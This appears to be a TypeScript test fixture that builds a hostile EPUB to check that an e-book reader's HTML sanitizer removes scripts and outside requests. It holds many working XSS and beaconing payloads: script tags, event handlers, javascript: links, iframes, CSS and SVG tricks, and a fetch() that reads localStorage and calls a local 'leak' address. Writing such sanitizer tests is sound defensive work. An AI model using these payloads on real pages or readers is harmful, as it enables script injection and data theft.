/**
 * A book that attacks Bard in every way its cleaner knows of (plan 4.2 Task 1).
 * Tests only. `HIT` is what a script that gets through does; `LEAK` is an
 * address that nothing may ask for.
 */
import { makeEpub } from './makeEpub';

export const LEAK = 'http://localhost:5199/leak';
export const HIT = "(parent.pwned=(parent.pwned||[])).push(1);parent.localStorage.getItem('x');fetch('http://localhost:5199/leak?js')";
const HIT_ATTRIBUTE = HIT.replace(/&/g, '&amp;').replace(/"/g, '&quot;');

export interface Attack {
  name: string;
  body: string;
  head?: string;
  /** A harmless neighbour, as a selector that must still be there. */
  stays: string;
}

export const ATTACKS: Attack[] = [
  { name: 'script', body: `<script>${HIT}</script><p class="a">x</p>`, stays: 'p.a' },
  { name: 'script file', body: `<script src="evil.js"></script><script src="${LEAK}?script"></script><p id="n">x</p>`, stays: 'p#n' },
  { name: 'script in the head', head: `<script>${HIT}</script>`, body: '<p>x</p>', stays: 'p' },
  { name: 'handlers', body: `<img src="none.png" onerror="${HIT_ATTRIBUTE}" alt="map"/><p onclick="${HIT_ATTRIBUTE}" lang="de">x</p><details open="" ontoggle="${HIT_ATTRIBUTE}"><summary>s</summary></details>`, stays: 'img[src="none.png"][alt="map"]' },
  { name: 'javascript links', body: `<p><a class="js" href="javascript:${HIT_ATTRIBUTE}">x</a><a class="js" href=" java&#x9;script&#x3a;${HIT_ATTRIBUTE}">y</a><a href="#note">z</a></p>`, stays: 'a[href="#note"]' },
  { name: 'data links', body: `<p><a href="data:text/html,&lt;script&gt;1&lt;/script&gt;">x</a><a href="ch2.xhtml#a">y</a></p>`, stays: 'a[href="ch2.xhtml#a"]' },
  { name: 'frames', body: `<iframe src="${LEAK}?frame"></iframe><iframe srcdoc="&lt;script&gt;${HIT_ATTRIBUTE.replace(/&/g, '&amp;')}&lt;/script&gt;"></iframe><p>x</p>`, stays: 'p' },
  { name: 'objects', body: `<object data="${LEAK}?object"><p class="instead">text instead</p></object><embed src="${LEAK}?embed"/>`, stays: 'p.instead' },
  { name: 'base', head: `<base href="http://localhost:5199/leak/"/>`, body: '<img src="map.png" alt=""/>', stays: 'img[src="map.png"]' },
  { name: 'refresh', head: `<meta http-equiv="refresh" content="0;url=${LEAK}?refresh"/>`, body: '<p>x</p>', stays: 'p' },
  { name: 'forms', body: `<form action="${LEAK}?form"><p class="in">x</p><input name="a"/><button formaction="${LEAK}?b">send</button></form>`, stays: 'p.in' },
  { name: 'pictures from outside', body: `<img src="${LEAK}?img" alt="gone"/><img src="//localhost:5199/leak?slashes" alt=""/><img srcset="${LEAK}?srcset 2x" src="map.png" alt=""/><video poster="${LEAK}?poster" src="${LEAK}?video"></video><audio src="${LEAK}?audio" autoplay=""></audio>`, stays: 'img[alt="gone"]' },
  { name: 'styles from outside', head: `<link rel="stylesheet" href="${LEAK}?css"/><style>@import "${LEAK}?import"; @import url(${LEAK}?import2); @font-face{font-family:x;src:url(${LEAK}?font)} p{background:url('${LEAK}?bg');font-family:x} i{background:\\75rl(${LEAK}?escaped)} b{background:image-set("${LEAK}?set" 1x)}</style>`, body: `<p style="background:url(${LEAK}?inline);color:red">x</p><i>i</i><b>b</b>`, stays: 'p[style*="color"]' },
  { name: 'prefetch', head: `<link rel="preload" as="image" href="${LEAK}?preload"/><link rel="prefetch" href="${LEAK}?prefetch"/><link rel="dns-prefetch" href="//localhost:5199"/>`, body: '<p>x</p>', stays: 'p' },
  { name: 'drawing with a script', body: `<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" width="10" height="10"><script>${HIT}</script><rect width="5" height="5" onclick="${HIT_ATTRIBUTE}"/><a xlink:href="javascript:${HIT_ATTRIBUTE}"><text>x</text></a><image xlink:href="${LEAK}?svg" width="1" height="1"/><rect class="fill" fill="url(${LEAK}?fill)"/><foreignObject width="9" height="9"><body xmlns="http://www.w3.org/1999/xhtml" onload="${HIT_ATTRIBUTE}"><p>f</p></body></foreignObject></svg>`, stays: 'svg rect' },
  { name: 'drawing that changes a link', body: `<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink"><a id="l"><circle r="5"/><animate attributeName="href" values="javascript:${HIT_ATTRIBUTE}" fill="freeze"/><set attributeName="xlink:href" to="javascript:${HIT_ATTRIBUTE}"/></a></svg>`, stays: 'svg circle' },
  { name: 'drawing in a picture', body: `<img alt="svg" src="data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg'%3E%3Cimage href='${LEAK}?nested'/%3E%3C/svg%3E"/>`, stays: 'img[alt="svg"]' },
];

/** The attacks as whole chapters, as a book has them. */
export function rawChapter(a: Attack): string {
  return `<?xml version="1.0" encoding="UTF-8"?>
<?xml-stylesheet type="text/css" href="${LEAK}?instruction"?>
<html xmlns="http://www.w3.org/1999/xhtml" xmlns:epub="http://www.idpf.org/2007/ops"><head><title>${a.name}</title>${a.head ?? ''}</head><body>${a.body}<p epub:type="note" id="end">${a.name}, the end.</p></body></html>`;
}

/** Kinds under which a browser runs what is in a page. */
const TYPES = ['application/xml', 'text/xml', 'application/xhtml+xml; charset=utf-8', 'Application/XHTML+XML', 'text/html;charset=utf-8', 'image/svg+xml; x=1', 'text/plain'];

export function hostileEpub(): Promise<Uint8Array> {
  return makeEpub({
    title: 'The Hostile Book',
    author: 'M. Allory',
    chapters: [
      ...ATTACKS.map((a) => ({ title: a.name, body: rawChapter(a), raw: true })),
      { title: 'As a web page', path: 'page.html', mediaType: 'text/html', raw: true, body: `<title/><p>before<script>${HIT}</script><img src=x onerror="${HIT_ATTRIBUTE}"><p>after` },
      ...TYPES.map((mediaType, i) => ({ title: mediaType, path: `type${i}.${i % 2 ? 'xhtml' : 'xml'}`, mediaType, raw: true, body: rawChapter({ ...ATTACKS[0]!, name: mediaType }) })),
      // Things that lead back to the chapter itself: the engine served it uncleaned then, the second time.
      { title: 'A circle', path: 'circle.xhtml', raw: true, body: rawChapter({ name: 'circle', stays: 'p', body: `<script>${HIT}</script><img src="gone.png" alt=""/><img src="circle.xhtml" alt=""/><svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink"><a xlink:href="circle.xhtml"><text>x</text></a><use xlink:href="circle.xhtml"/><image xlink:href="gone.png"/></svg>` }) },
      { title: 'Names', path: 'names.html', mediaType: 'text/html', raw: true, body: '<img name="defaultView" src="gone.png"><img name="body" id="documentElement"><form><input name="childNodes"><p>names, the end.</form>' },
      { title: 'As a drawing', path: 'page.svg', mediaType: 'image/svg+xml', raw: true, body: `<svg xmlns="http://www.w3.org/2000/svg" onload="${HIT_ATTRIBUTE}"><script>${HIT}</script><rect width="50" height="50"/></svg>` },
    ],
    files: { 'evil.js': HIT, 'a.css': '@import "b.css";', 'b.css': '@import "a.css"; p{background:url(names.html)}', 'outside.css': `@import "${LEAK}?file";` },
  });
}
